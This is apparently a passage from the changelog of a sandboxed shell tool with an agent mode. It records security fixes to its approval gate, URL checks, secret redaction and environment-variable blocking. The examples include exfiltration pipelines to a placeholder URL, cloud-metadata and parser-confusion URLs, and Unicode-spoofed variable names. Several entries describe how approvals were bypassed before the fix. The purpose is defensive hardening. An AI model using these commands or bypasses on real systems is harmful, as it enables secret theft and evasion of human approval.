  ML-KEM, encrypted PKCS#8 and PKCS#12, as `.der`, base64 and `KEY=` text).
- **Fixed (the escape view rewrote the whole output, D-M2):** when a secret is
  found only in the view with quote escapes, HTML entities or invisible
  characters decoded, the view is mapped back to the original text and only
  the secret's own span is replaced; every other escape stays byte for byte.
  A placeholder after decoding (`&lt;your password&gt;`) is no secret.
- **Fixed (LOWs):** S-L1: `CL`, `_CL_`, `LINK`, `_LINK_` (MSVC), `SQLCMD*`,
  `FC`, `COMPOSER`, `TOOLCHAINS`, the `*ENV_ROOT` homes (`PYENV_ROOT`,
  `RBENV_ROOT`, `NODENV_ROOT`), `NVM_DIR`, `NVM_BIN`, `FNM_DIR`, `SDKMAN_DIR`,
  `HEX_HOME`, `PDM_*`, `HATCH_*`, `ZIG_*`, `DART_SDK`, `FLUTTER_ROOT`,
  `PUB_CACHE`, `NDK_HOME`, `MATLABPATH`, `OCTAVE_HOME`, `CHROMIUM_PATH`, the
  Visual Studio `*INSTALLDIR` names, `MSYS_NO_PATHCONV`, `WSL_INTEROP`,
  `NVIM_APPNAME`, `AGE_IDENTITY` and `SWIFTPM_CUSTOM_BIN_DIR` are steering
  names. S-L2: base64 of a DER key is found at any offset into a run, so one
  behind words and three or more prefix bytes is refused. S-L3: .NET's
  `[Environment]::SetEnvironmentVariable("NAME", "v")`, `setx -m NAME v`
  (and `/m`), an Office 365 / Teams incoming webhook URL, the plist pair
  `<string>password</string><string>v</string>` and a name with `@` for `a`
  (`p@ssword=v`) are redacted. D-L1: a percent-encoded `@` or `:` in a URL's
  user information (`http://user%40corp.com:pw@host/`), which RFC 3986 asks
  for, is no longer refused as ambiguous; in the host it still is.
- **Fixed (round 94 CI):** a control character in a URL (`web_get("https://h/\nX: 1")`)
  is E_BAD_ARG again, still before any request or approval; the ambiguous
  authorities stay E_POLICY_DENY. `ls()` returns its rows sorted by name on
  every OS (byte order, as GNU `ls` in the C locale), where it followed the
  file system's order (hashed on ext4), so a list built from it, and an
  archive built from that list, differed between Linux and Windows.

### Shell language (round 96c)

- **Security (`ish -b`, agent mode):**
  - S-H1: a program that reads a pipeline whose stages run at the same time is given all of its input before it starts, and its approval binds a digest of those bytes (`|stdin sha256:...`). The stages before it run to their end, held within the memory budget (past a quarter of it the run ends with E_BUDGET_EXCEEDED). Round 94c bound a digest of the earlier commands' text, so `sh gen.sh | curl -d @- URL` sent a rewritten `gen.sh`'s output on the old approval (a script run as a command has no approval of its own), as did a program that reads a file it does not name. Only a literal in-process `yes` is still bound by its words and streams. Human mode streams as before. The shell's own standard input, when it is a pipe or a file (`printf x | ish -b --agent -c 'env cat'`, or a script run as `sh FILE` that a parent pipes into), is read whole before a program is given it and bound the same way, so `echo ok | sh send.sh` approved does not approve `cat s.env | sh send.sh`; what the program leaves is the next command's. A terminal or the null device is inherited as before.
  - S-M2: on Windows a program's word is read as the MSYS runtime reads it in more spellings: a mount prefix in any case (`/TMP/x`, `/Tmp/x`), `..` collapsed after a mount (`/tmp/../tmp/x`, `/usr/bin/../../x`), and `/proc/self/root` and `/proc/self/cwd` nested in each other (`/proc/self/root/proc/self/cwd/x`, `/PROC/SELF/CWD/x`). A key file named so is E_POLICY_DENY, and another file is bound by its content.
  - S-L4: the command of `start ""`, `start "title" /b`, `start /affinity N`, `start /node N`, `flock f -c "CMD"` and `parallel ::: "CMD"` is judged as the program, so a steering variable in it is refused (exit 77).
  - S-L5: a variable exported bare and assigned later (`export TZ; TZ=/etc/x; env true`) is refused before an approval token is issued, not after.
  - S-L7: `xargs PROG` binds the content of each file named on its input (`echo p.py | xargs python`, `xargs python < list`, also through a wrapper).
- **Fixed (`ish -b` pipelines):**
  - B-H1: `head -n -N`, `head -c -N` (`--lines=-N`, `-n-N`) after a program read all of its output (they printed what had come in the first block).
  - B-H2: a `seq` or `timeout` first stage, an endless device (`cat /dev/zero | env head -c 3`, `cat /dev/urandom | od ...`) and a `sed` that runs as a program (`sed 's/y/z/w f'`) stream into a program stage; an in-process `seq` writes as it goes and stops when its reader is done.
  - B-H3: a program inside `$( )` in a `while read` loop over a program's pipe leaves the rest of the loop's input (`env seq 3 | while read a; do x=$(env echo s); echo $a$x; done` prints three lines).
  - B-M1: a program is no longer ended a second after its reader is done. On Windows a program of the MSYS runtime ends itself at its next write, as on Unix (its pipe is closed), and for any other program the reader's end of the pipe is kept and the program is ended at its first write after that (status 141), as SIGPIPE ends it in bash; one that writes nothing more runs to its end (`sh -c 'echo a; sleep 2; touch done' | head -1` creates `done`). Elsewhere the OS's SIGPIPE does it.
  - B-M2: `tr` fed by a program passes its output on in 4 KiB blocks, so its status under `pipefail` is bash's (`env printf 'a\nb\n' | tr a A | head -1` is 0).
  - B-M3: `>f 2>f` opens `f` twice, as bash does, so the error output overlays the start of the standard output (`echo out >f 2>f; ... >&2` gives bash's bytes); `2>&1` still shares one file.
  - S-L6: after a pipeline whose stages run at the same time, each file it wrote (`tee f`, a program's `> f`) is recorded once, before it was truncated, and sealed when the last stage ends, so `undo` restores it (it gave E_BAD_STATE "changed after this step" when a slower stage wrote the file after the first one ended).
  - B-L1: an arithmetic error about a constant names the expression up to that constant, as bash does (`$(( 1 + 2#z + 1 ))` names `1 + 2#z`; `$(( 1e3 ))` names `1e3`, not `1e3 `).
  - B-L6: a command word with a `/` that ends in `/` is bash's `Is a directory` (126) or `No such file or directory` (127), not "program path has no file name".
  - B-L7: an obsolete count that is not the first word (`head -q -1 f`, `tail -q -1 f`) is GNU's error (status 1).
  - Not changed: B-M4, a `cd` in a stage of a pipeline with a program (`env yes | { cd d; env head -1; }`), still runs on the earlier path, since `cd` changes the directory of the whole process the stages share.
  - Round 94's CI failure on Linux and macOS (`posix_round68c`): a pipeline of in-process stages only whose later stages are readers the timing model knows (`while true; do touch f$i; ...; done | { read a; }`, `... | while read a; do ...; break; done`) runs on the round 68c timing model again, so the number of files it leaves is bash's on every platform rather than a race between threads.

### Security (round 94a)

- **Fixed (a URL whose host two parsers read differently, S-M1):**
  `http://example.com\@127.0.0.1/` is `example.com` to the WHATWG parser the
  checks used (and to curl 8.23) and 127.0.0.1 to older curl, so a loopback or
  metadata URL reached the approval gate in `tool_exec("curl")`, the agent
  API and the `ish mcp serve` curl tool. `security::url_authority_ambiguity`
  now refuses (E_POLICY_DENY, before any approval, in every mode) an http(s)
  or ws(s) URL with a control character anywhere, anything but two slashes
  after the scheme, a backslash or white space in the authority, more than
  one `@` there, a percent-encoded `@`, `/`, `\`, `:`, `?` or `#` there, or a
  `%` in a host that is not a bracketed IPv6 address. Every host check runs
  it (`refuse_literal_internal_url`, so `web_*`, `http_*`, `tool_exec` curl,
  wget and the other URL words, the MCP tools; `reach_of_url`; service
  endpoints; the `IRONSHELL_NET_ALLOW` matcher). The host the WHATWG parser
  finds must also equal the host RFC 3986 delimits in the same text, and an
  `@` after the authority (`http://a/b@127.0.0.1/`) is judged by the host
  after it too, so that reading cannot reach an internal address. A test
  compares the judged host with the host the installed curl picks.
- **Fixed (curl globbing came back on, S-M2):** `--no-globoff` is refused,
  and `tool_exec` puts `--globoff`, `--proto =http,https` and
  `--max-redirs 0` back at the start of every operation `--next` or `-:`
  opens, since curl resets them there; so `-T "{../outside/f,up.txt}"` and
  `-o "#1"` are one literal name, as the jail judged them. The prefix now
  also applies in human mode under an egress allowlist.
- **Fixed (escaped quotes and invisible characters hid secret names, S-M4):**
  JSON whose quotes are written `"` (System.Text.Json's default) or
  `'` is decoded as `\"` is, inside a string and bare; the text is also
  judged with `\x22`, `&quot;`, `&#34;`, `&apos;`, `\'` and `\\"` read as
  quotes (S-L3). The invisible characters folded out of a name are now
  Unicode's whole `Default_Ignorable_Code_Point` set (read from the ICU data
  the URL parser already links), plus U+2800 and U+FFF9 to U+FFFB, where a
  hand-made list of 11 missed U+034F, U+061C, the variation selectors, the tag
  characters, the Hangul fillers and others.
- **Fixed (LOWs):** `ERL_*`, `ELIXIR_*`, `MIX_*`, `CYPRESS_*`, `ELECTRON_*`,
  `PUPPETEER_*`, `PLAYWRIGHT_*`, `SASL_*`, `ODBC*`, `LDAPTLS_*`, `LDAPCONF`, `KRB5*`,
  `ORACLE_*`, `OCAML*`, `NIX_*`, `GUIX_*`, `CONAN_*`, `VCPKG_*`, the suffixes
  `_EXEC`, `_EXECUTABLE`, `_EXECUTABLE_PATH`, `_BINARY`, `_BINARY_PATH`,
  `_BIN`, `_DIST_PATH`, `_PACKAGE_PATH`, `_LIBS`, and `CHROME_PATH`,
  `GETCONF_DIR`, `TNS_ADMIN`, `GHC_ENVIRONMENT`, `GHC_PACKAGE_PATH`,
  `STACK_ROOT`, `STACK_YAML`, `CABAL_DIR`, `CABAL_CONFIG` are steering names
  (S-L1). Base64 of a DER key is found behind a prefix of any length, at every
  4-character boundary of a run (S-L2). `setx /M NAME v` and setx's other
  options, and Slack and Discord webhook URLs, are redacted (S-L3). A metadata
  address in a curl glob (`169.254.169.{254}`, `[250-254]`) or inside code or
  an option (`fetch("http://169.254.169.254")`, `ProxyCommand="nc ... 80"`)
  is found by `extract_metadata_hosts` (S-L4).
- **Tests:** the installed-curl option-table check moved from `src/builtins.rs`
  to `tests/round94a_security.rs` (a source file may not spawn a program
  directly), reads an argument written `[x]` or as a bare word (macOS curl's
  `--preproxy [protocol://]host[:port]`), and compares only options both know.

### Security (round 92a)

- **Fixed (a curl flag hid the URL after it, S-M1):** `tool_exec("curl")`
  read `--form-escape`, `--tls-earlydata` and `--mptcp` as taking a value, so
  the URL after them (loopback, metadata) was never judged and reached the
  approval gate. How many words an option takes now comes from curl's own
  option list (`CURL_LONG_OPTIONS`, every long option of curl 8.23 with its
  argument kind, and the short options), never from the allowlist; a unit
  test checks the allowlist against it and the list against the `curl` on
  PATH. An option curl does not have and a flag given `=value` are refused,
  `--follow` is refused as `-L` is, and an option value that reads as a URL
  (`-A 127.0.0.1:80/x`, `--referer http://169.254.169.254/`) is judged as one,
  so a wrong entry cannot hide a URL again.
- **Fixed (the curl token did not bind some files it sends, S-M3):**
  `preflight_curl` returns every file the words make curl read (bodies,
  uploads, form parts, header and cookie files, certificates), however it is
  spelled (`-sd@f`, `-sTf`, `--data-urlencode n@f`, `--url-query n@f`,
  `-F a=<f`), and `guard_exec_reading` binds each by its content hash, or as
  `absent` when it does not exist yet. The check and the token use one walk.
- **Fixed (escaped JSON and invisible characters hid secret names, S-M5):**
  a double-quoted string holding `\"` is decoded as JSON and its text judged by
  every redaction rule, up to four levels deep (`to_json` of a record holding a
  `to_json` string, `{"msg":"{\"password\":\"x\"}"}`, logfmt
  `body="{\"api_key\": \"x\"}"`), and written back with JSON's escapes; escaped
  pairs outside a whole string are judged too. Text is also read with the
  zero-width characters, joiners, direction marks, word joiner, invisible
  operators, BOM and soft hyphen next to a letter removed
  (`pa\u200Bssword=x`); when that reading hides more, it is the output.
- **Fixed (redaction text gaps, S-L1):** CDATA element text,
  `<key>NAME</key><value>x</value>`, `setx NAME value`, a properties line with
  a space separator, a connection string's `AccountKey=...==;` (the value ends
  at the `;` before the next `Name=`; `AccountKey` and `SharedKey` are secret
  names) and Markdown table cells under a secret-named header. Prose
  (`password is x`) is left as a documented limit.
- **Fixed (base64 of a DER key behind a byte or two, S-L3):** the run is
  judged after one or two leading bytes of any value, so `cat`, `grep` and
  `search_code` refuse or redact it. Keys reached through `ish -b git show`,
  `tar -T` lists and `xargs` input stay a documented limit (`src/posix.rs`).
- **Fixed (`MAGIC` was not a steering name, S-L4).**
- **Fixed (`tool_exec` skipped option-attached values, S-L6):** for tools
  other than curl, the text after `=` and after the first one and two letters
  of an option word is judged as a URL or a path (`-C../x`, `--git-dir=../x`,
  `-cf../x.tar`).
- **Fixed (a glob's not-found hint counted matches past links, S-L5 part):**
  in agent mode the hint no longer says how many matches were links leading
  out of the workspace. The `--explain` answers that are looser than the run
  (`approve` or `allow` for `delete_role` on a key, `gpg_decrypt`, `rga`
  through a junction) are unchanged: the run refuses those calls, so each
  errs on the safe side.

### Data & Ops (round 92b)

- YAML: a block mapping key that holds an apostrophe or a lone `"`
  (`it's: x`, `O'Reilly: author`, `a"b: 1`) is a key, as PyYAML reads it; a
  quote opens a quoted scalar only at the start of a key (or after a flow
  indicator, a tag or an anchor). A one-line file was a String and any other
  was refused as invalid, so `config_edit` told the user to fix a valid file.
  A `config_edit` key path takes such a key as written (`"O'Reilly"`): a quote
  opens a quoted segment only at the start of a segment.
- YAML: a quoted scalar over several lines inside a flow collection
  (`{v: 'a\n\n  b'}`, `[ "a\` then `b" ]`) folds as PyYAML folds it, as it
  already did in block context: each empty line is a line break, and in double
  quotes a `\` at the end of a line joins the lines with nothing between (an
  empty line was dropped and the escaped break left a space).
- `project_version` and `project_name` read a `package.json` (and any other
  manifest) that starts with a UTF-8 BOM; `project_version()` said the
  version was missing and `{all: true}` left the file out.
- `project_version` reports an unquoted number as the file writes it: a
  Chart.yaml `appVersion: 1.10` is `"1.10"` and `version: 1.0` is `"1.0"`
  (they were `"1.1"` and `"1"`); the same for a pyproject.toml
  `version = 2.10`.
- `tar_create`, `zip_create` and `zip_add` take an Array of member paths (a
  computed list, flattened; an `ls()` row counts as its `path`), so
  `tar_create("old.tar.gz", ls("logs") | where(...))` archives the files a
  script selected. Each listed member goes through the same checks as a named
  one (workspace jail, protected files, `{exclude: [...]}`); an empty list is
  `E_BAD_ARG`, and a list element that is no path gets a hint naming both
  forms (the old hint said to pass separate arguments, which a computed list
  cannot do).

### Shell language (round 94c)

- **Changed (`ish -b` pipelines, B-H1/S-H1, B-H2, B-H4, B-H5, B-M1):** a pipeline in which any stage runs a program, or whose endless source feeds a loop, group, `if` or a stage with an effect, runs its stages at the same time over OS pipes of 64 KiB, each stage once (`run_streaming` in `src/posix.rs`). A program stage gets the pipe as its standard input or output; an in-process stage runs on its own thread with a subshell's state, reads the pipe as it comes (`utility_live`: a tool that may stop takes what its words ask for and leaves the rest, `cat`/`tr`/`tee -a` pass each block on, other filters pass on their output for the complete lines so far) and writes to the next pipe as it goes. A stage that ends closes its pipe: a program writer gets EPIPE and is ended a second later if it goes on, an in-process writer stops with status 141. So `yes | sh -c 'echo run >> log; head -1'` writes `log` once (twice before; a second approval in agent mode), `env seq 1 3000000 | awk 'END{print NR}'` takes 0.2 s (7.8 s), a compound stage's own `>>` is written once, `sh -c 'while :; do echo y; done' | env cat | head -1` ends and ends at `--timeout` (status 69), an endless producer through `awk 1`, `env cat`, `nl`, `fold`, `xargs` or `tee FILE` stops when its reader is done, and `env yes | { head -1; echo mid; head -1; }` is `y mid y`. Pipelines of in-process stages only keep their path; their trial runs no longer run a program or write a file (`write_stream` under `probing()`), and an endless source a later program stage did not stop is refused rather than run again. In agent mode a program reading a live pipe binds a digest of the upstream commands' text, and only when those are programs or a literal `yes`.
- **Fixed (`ish -b`):**
  - B-H3: a program inside a `while read` loop, group or `if` gets the rest of a piped input on its own pipe and what it does not read is given back (a regular file: a file sharing the offset), so `ls | while read f; do cp "$f" d/; done` copies every file and `printf 'a\nb\nc\n' | while read f; do env true; echo $f; done` prints `a b c`.
  - An in-process stage of such a pipeline that reads all of its input (`env yes | sort`) ends the run with E_BUDGET_EXCEEDED past a quarter of the memory budget; a filter whose reader has ended stops (`prog | uniq | head -1`); `grep -c -m N` stops an endless producer as `grep -m N` does.
  - B-L1: `test -v PIPESTATUS` is false before the first command has finished.
  - B-L2: `printf '%.3q'` cuts the quoted text (`a\ `).
  - B-L3: an arithmetic error names bash's error token (`a='1+'; echo $((a))` names `1+` and `+`; `$((3**-1))` names `1`), and the expression keeps its trailing blanks.
- **Security (`ish -b`, agent mode):**
  - S-M3: on Windows the key-file check and the approval's content binding read a program's words as an MSYS program does: the mount table of each MSYS installation on PATH (`/tmp` is `%TEMP%`, `etc/fstab`, the root), `/proc/cygdrive/X/...`, `/proc/self/cwd/...`, `/proc/self/root/...`, and `..` after a link or junction applied to its target. A `/proc/` word naming another process's files, a descriptor above 2 or the registry is refused (E_POLICY_DENY, exit 77).
  - R93 S-L4: `start`, `runas`, `chroot`, `flock` and `parallel` join the wrappers whose command is judged as the program (`nice`, `timeout`...), also when the wrapper is a shell script on PATH.

### Shell language (round 92c)

- **Changed (`ish -b` endless producers, B-H1, B-H2, B-M3):** the list of reader spellings that could stop an endless producer (`head -n N`, `sed Nq`, `grep -m N`...) is replaced by one mechanism for any filter and any reader. Each tool declares once (`stage_use` in `src/posix.rs`) whether it passes its input on and whether it may stop before the end; the stages after an endless producer (an in-process `yes`, a huge `seq`, a device, a `while :` loop or a program) are run on growing prefixes of its output (256 bytes doubling, or 64 KiB / 1 MiB / 16 MiB for a program or compound stage), with every shell state saved and put back, and the producer is stopped once they finish without reading all of it. `env yes | sed 1d | head -1`, `env yes | grep -m1 -n .`, `env yes | head --lines=1`, `env yes | sed -n '1{p;q}'`, `env yes | { head -1; }`, a breaking `while read` loop, `yes | head`, `yes | tail -n +2 | head -1`, `seq 1 100000000 | uniq | head -1` and an endless loop into `sed 1d | head -1` end at once with bash's output; they hung or grew until `--timeout`. A trial run is made only on stages with no outside effect (and, in agent mode, no program); its `>`/`>>` redirections write nothing. `head`/`tail` take `--lines`, `--bytes`, `--quiet` and `--silent`. The refusal of an endless input that nothing stops now names the stages that read all of it.
- **Fixed (`ish -b`):**
  - B-M1: a program ended under `--timeout` inside a Windows job object is not also given to `taskkill` (1 to 3 s each).
  - B-M2: a word with a `[` and no later `]` is not globbed, so `[ $i -lt N ]` in a loop no longer reads the directory.
  - B-M4: on Windows a program given `/dev/stdin`, `/dev/fd/0` or `/proc/self/fd/0` as a word gets its piped input as a file it can open by that name.
  - B-L1: `[ -v PIPESTATUS ]` is true.
  - `sed` takes GNU's `first~step` address (`sed -n '1~2p'`), which ran the external sed.
  - B-L2: `wc -w` and `wc -L` follow a script's own C locale (ASCII blanks; one column per printable ASCII byte).
  - B-L3: `printf %Q` is bash 5.2's (`%q` with the precision applied first).
  - B-L4: `grep -E` with a quantifier that has nothing before it (`*a`, `x|+a`) runs in-process with GNU's warning; it fell to the external grep, which printed none.
  - B-L5: the warning for an unclosed `%(` names the NUL byte, as bash's does.
  - B-L6: an arithmetic error in a variable's value names that value, and a self-referring variable stops at bash's 1024th level with bash's message and error token.
- **Security (`ish -b`, agent mode; exit 77, E_POLICY_DENY, before approval):**
  - S-L2: a program word naming a link-local or cloud-metadata host, in any spelling the shared `safety` check reads (`curl http://169.254.169.254/`, `0xa9fea9fe`, `metadata.google.internal`).
  - S-M2: on Windows, a device-namespace path that is not a drive path (`//?/GLOBALROOT/Device/...`, `\\.\HarddiskVolume3\...`); the key-file check also judges the canonical path of each operand.
  - S-M4: the command of `find -exec`/`-execdir`/`-ok`/`-okdir` and of any wrapper is judged as a program; `env -S` with `${` is refused; `xargs` running `env`, `sudo` or `doas` is refused.

### Security (round 90a)

- **Fixed (`--explain` allowed reads and calls the run refuses, S-H1):** the
  subject of `head`, `tail`, `wc` (not a flag) and `csv_columns` (not text with
  a line break) is judged as the path those builtins read, so
  `head("../outside/x")`, a junction out of the workspace and `tail("k.der")`
  are `deny` (a computed subject is `unknown`; piped text stays `allow`).
  `approve(...)` is `deny`, as the run refuses it. A `Destructive` builtin the
  dispatcher guards is `deny` when a String argument names an existing file
  outside the workspace (`git_reset("../x")`).
- **Fixed (`--explain` allowed a computed variable name, S-H2):** `set_env`,
  `env_set` and `env_unset` with a name the explanation cannot fold
  (`set_env(lower("PATH"), "x")`, `env_unset(xs[0])`, a lambda parameter) are
  `unknown` with a hint, never `allow`.
- **Fixed (non-ASCII variable names reached Python as steering names,
  S-H3):** `env_name_steers_children` refuses any name that is not all ASCII.
  Python on Windows builds `os.environ` with `str.upper()`, which folds `ı`
  (U+0131) to `I` and `ſ` (U+017F) to `S`, so `PıP_INDEX_URL` and
  `ſSL_CERT_FILE` arrived as `PIP_INDEX_URL` and `SSL_CERT_FILE`. The rule is
  the one `set_env`, `env_set`, `env_unset` and `ish -b` (`export`, prefixes,
  `env NAME=v`) share.
- **Fixed (curl read and wrote files and followed redirects, S-M1):**
  `tool_exec("curl")` refuses `-L`/`--location`/`--location-trusted`, a URL
  that starts with `@` (`--url @file`), a `-w`/`--write-out` format that is
  `@file` or holds `%output{` (curl 8.3+ writes the file it names), and judges
  every `;headers=@file`/`<file` part of `-F` as a file read. curl runs with
  `-q -g --proto =http,https --max-redirs 0`, and the MCP client's curl does too.
- **Fixed (network tokens did not bind what is sent, S-M3):** a network
  approval binds the body hash of `web_post`, `web_json_post`,
  `web_form_submit` and `web_graphql`, the method, headers and body of
  `web_rest_api`, the file of `web_upload_file`, the path of `web_download`,
  and (`safety::bind_network_context`) the content of every argument that names
  an existing file (`gh.pr("create", "--body-file", f)`, `scp_upload`, the
  images of `ai`), without splitting long prompts into words. The `ish -b`
  side (S-M3 item 4) belongs to `src/posix.rs` and is not changed here.
- **Fixed (keys the content rule missed, S-M4):** an SSH.com (SECSH) private
  key with a body, a minisign secret key (`RWRTY0Iy`/`RWQAAEIy` and 100+ base64
  characters), and a SQLite database, WAL or journal file holding a DER private
  key as a blob (a scan for a DER SEQUENCE that `binary_protected_kind` judges a
  private key, in 64 KiB-overlapping chunks) are protected: `cat`, `sql`,
  `sql_value`, `db_sqlite_dump` and `ish -b cat` fail with `E_POLICY_DENY`. The
  SECSH and minisign text is redacted in agent output.
- **Fixed (approval errors showed an outside file's size and time, S-M5):** a
  file outside the workspace is still bound into the token by its size and
  modification time, but `hide_outside_stamps` removes the `stamp:` entries from
  the approval record shown, so the error no longer says whether the file
  exists or how large it is. The token itself still changes with the file.
- **Fixed (steering names, S-L1):** `CONDARC`, `MAMBARC`, `R_ENVIRON`,
  `RUBYGEMS_GEMDEPS`, `IPYTHONDIR`, `MPLCONFIGDIR`, `NMAPDIR`, `JUSTFILE`,
  `MSYSTEM`, `CHERE_INVOKING`, `EMACS`, `LESSSECURE`, `AS`, `NM`, `RANLIB`,
  `OBJCOPY`, `OBJDUMP`, `READELF`, `STRIP`, the families `NVCC_*`,
  `JUPYTER_*`, `IPYTHON*`, `PULUMI_*`, `VALGRIND_*`, `MSYS2_*`, and the
  suffixes `_EDITOR` and `_LIBRARY_PATH`. The `...RC` rule exempts `SRC`, `ARC`
  and `ORC` only alone or after `_`, so `CONDARC` is no longer exempt.
- **Fixed (explanation and `curl()` disagreed with the run, S-L2):** the central
  guard's literal internal-URL refusal covers every name of the `web_get` code
  (`builtins::same_implementation`), so `curl("http://169.254.169.254/")` is
  `E_POLICY_DENY` with no token. `--explain` says `deny` for a loopback or
  metadata URL given to `web_get`, `http_get`, `curl`, `fetch` and `scrape`
  (judged as agent mode judges it), for `net_connect` to a metadata host, for
  `rmdir` of the workspace root, and for a `tool_exec("curl", [...])` the
  option check refuses (`builtins::explain_tool_exec_refusal`). `env -C` is
  `src/posix.rs` and is not changed here.
- **Fixed (redaction gaps, S-L3):** XML element text under a secret element
  name or a secret `key`/`name`/`id` attribute, the `value` attribute of a tag
  whose `key`/`name` is secret, JSON and TOML keys written with `\uXXXX` or
  `\xHH` escapes, npm tokens (`npm_`), SendGrid keys (`SG.`), SECSH and minisign
  key text. Error previews (`short_value`, the pretty-printer's `truncate`) are
  redacted before they are cut (`safety::redact_before_cut`), so the prefix of
  a cut secret no longer shows; `requires` and `needs` are placeholder words,
  so `input_read_password: requires approval` is shown as written.
- **Known limits (S-L4, notes only):** the `npm.run` and `make.run` tokens do
  not bind `package.json` or the `Makefile` (the documented limit for files a
  program reads unasked); a host name such as `nip.io` or `localtest.me` that
  resolves to loopback reaches the approval step, and is judged after
  resolution, past the gate. The `--url @file` write it noted is gone with the
  S-M1 refusal.

### Data & Ops (round 90b)

- `config_edit` edits a YAML file of one document that starts with `%YAML`
  or `%TAG` directives and `---`, or ends in `...`, and keeps both (it said
  the file "holds several YAML documents"); a second document after the
  marker is still refused.
- `sql`, `sql_value` and `csv_columns` judge a `;`- or tab-separated `.csv`
  as `open` does: three or more columns are `E_BAD_ARG` with the delimiter
  hint, two are read with a note on stderr (they read one column, exit 0).
  The hint names the file (`from_csv(cat("b.csv"), ...)`, `gzip_read(...)`
  for a `.gz`, `csv_columns("b.csv", {delimiter: ";"})`), or says
  `from_csv(text, ...)` for text; it named `f.csv` whatever was read.
- `date_parse` reads an RFC 2822 two-digit year as RFC 2822 section 4.3 says
  (`24` is 2024, `99` is 1999; it was the year 0024) and a three-digit year as
  1900 + yyy, and reads what Python's `email.utils` reads: `EST`, `PST` and
  the other US zones, a `(comment)` after the zone, names in any case, a
  weekday with no comma or space after it, and `+0099` as 99 minutes.
- `json_set` edits a JSON file with a UTF-8 BOM and keeps the BOM (it was
  "not valid JSON", with a hint to fix the syntax), and adds a key as the last
  member of its object in that object's layout, leaving every other byte as
  it was (the whole file was rewritten).
- A handle's preview and a `budget` page that shows only some of a table's
  rows print no `@const`, `@dict`, `@prefix` or `@suffix` line: `@const
  currency=USD` under `@items 800` read as true of all 800 rows when only the
  3 shown had it. A page still reads back as its rows with `aecon_decode`.
- A page from `budget(N, K)` prints in agent mode as the `--budget` page does:
  the rows, the `@page` line and the next-page `@hint` (it printed a Record
  with the page as an escaped string); the Record gains `max_tokens`.
- `semver_parse`, `semver_compare`, `semver_sort` and `semver_bump` refuse
  white space around a version, as `semver_valid` does, so
  `where(semver_valid)` keeps exactly what they take (`semver_sort` returned
  the padded string).
- The YAML reader refuses a key or a flow item that starts with `@`, a
  backtick, `%`, `,`, `]` or `}`, as it refused such a value and as PyYAML
  does (`@x: 1` was the key `@x`; `{@x: 1}` was the key `{@x`), and folds a
  plain scalar on the `---` line or after `? key` and `:` that goes on over
  the next lines (`--- x` then `y` is `"x y"`), which it refused.
- `median` and `percentile` give the finite answer for finite data whose
  spread passes the largest Float (`median([-1.7e308, 1.7e308])` is 0.0, not
  "float overflow"); `csv_columns` reads a `.csv.gz` or `.tsv.gz` as `open`
  does; `config_edit` of a list item with nothing on its line says so (it
  blamed a flow collection or an alias); `help("from_epoch")` says a Float is
  rounded down, not that its fraction is dropped.

### Shell language (round 90c)

- **Fixed (`ish -b` security, S-M2, S-M3, S-L2):**
  - A program's operands are judged for protected files (private keys, PKCS#12 containers, registry hives) in each spelling the program may resolve: an MSYS path (`/c/x`, `/cygdrive/c/x`) and a verbatim or device path (`\\?\C:\x`, `//?/C:/x`) were let through to approval. A directory given to an archiver, copier or recursive search (`tar cf - kd`, `zip -r`, `scp -r`, `rg`, `find`...) is walked (up to 20,000 entries) and refused with `E_POLICY_DENY` when it holds one. `--explain -b` walks it the same way and says `deny`.
  - The approval token of an external program binds a hash of the bytes a pipeline or a here-string gives it on stdin: a token approved for `echo ok | curl -d @- URL` no longer runs `cat s.env | curl -d @- URL`.
  - `env -C DIR` / `--chdir=DIR` is judged by the workspace jail before approval (`E_OUTSIDE_WORKSPACE`, exit 77).
- **Fixed (GNU bash 5.2 / coreutils 9.7 compatibility in `ish -b`):**
  - B-H1: an external program that feeds a stopping reader through in-process filters (`env yes | cat | head -2`, `| tr`/`grep`/`sed s///`/`cut`/`uniq` before `head`, `sed 1q`, `grep -m1`, `grep -q`, `head -c`, a `read` group) is ended when the reader has its share; it ran until `--timeout`, or forever, growing about 0.5 GB/s. A program's buffered output past a quarter of the memory budget ends the run with `E_BUDGET_EXCEEDED`, and `ish -b` checks the memory budget at each pipeline and loop pass.
  - B-H2: `$PIPESTATUS`, `${PIPESTATUS}`, `${PIPESTATUS-x}`, `${#PIPESTATUS}` and `$((PIPESTATUS))` are refused before anything runs (exit 77); they expanded to nothing.
  - B-M1: `\<` and `\>` are the start and the end of a word only, in `grep` and `sed`, BRE and ERE (they were `\b`).
  - B-M2: `+?`, `*?`, `??`, `{n}?` (ERE) and `\+\?`, `*\?` (BRE) apply the second quantifier to the quantified piece (`(a+)?`), not as lazy quantifiers.
  - B-M3: `printf '%(fmt)T'` of an argument that is not a number returns 1, as bash does.
  - B-M4: an unclosed `$[` is a syntax error (exit 2); it was printed as text.
  - B-M5: a script's own `LC_ALL=C` (or `LC_CTYPE`/`LANG`, in bash's order) makes the `${x#?}`-family trims, and when it reaches a child the in-process `wc -m`, `sed` and `grep`, work on bytes; the decision is made in one place (`Shell::c_locale`).
  - B-M6: on Windows a program of the MSYS runtime killed by a signal reports `128 + signal` (143, 137), not `signal * 256`.
  - B-M7: an endless in-process source into `grep -q`, a `read` group or a `while read ...; break` stops at once (`yes | grep -q y` is 0); it was refused with status 1.
  - B-L1: `tail -N` with more than one file is `option used in invalid context` (status 1).
  - B-L2: `tail -n 0` / `-c 0` prints nothing and opens no file (it printed headers).
  - B-L3: `grep -v ''` (one empty pattern, no `-x`/`-w`) stops before reading: nothing printed, status 1.
  - B-L5: an unclosed `%(` in a `printf` format is written as text with bash's warning; an unknown conversion (`%Y`) writes what came before it and fails with bash's `invalid format character` (they ran the external `printf`).
- **Not fixed:** B-L4 (`grep -Eo '{'`: GNU's own quirk), B-L6 (`ish:` message prefix, by design), B-L7 (a program that reads part of a pipe is given all of it: the stages run one after another).

### Security (round 88a)

- **Fixed (CLI error JSON leaked secrets, S-H1):** `SafetyError::to_json` now
  builds the whole error object and runs it through `redact_json` once, so a
  secret used as the key of an `error()` extra field, a secret in
  `did_you_mean`, and the `targets` and `blast_radius` of an approval record
  print as `[REDACTED]` on the agent-mode CLI (`-c`, script files,
  `--deterministic`). The `apv_` token is kept.
- **Fixed (`input_*` printed raw content and blocked past `--timeout`,
  S-H2/S-L2):** `input_table`, `input_select`, `input_multiselect`,
  `input_confirm`, `input_read_line`, `input_read_password`, `input_number`,
  `input_date`, `input_form`, `input_autocomplete`, `input_timeout`,
  `input_read_char` and `input_editor` refuse with `E_NO_UI` in agent mode
  after their arguments are checked and before anything is printed or read.
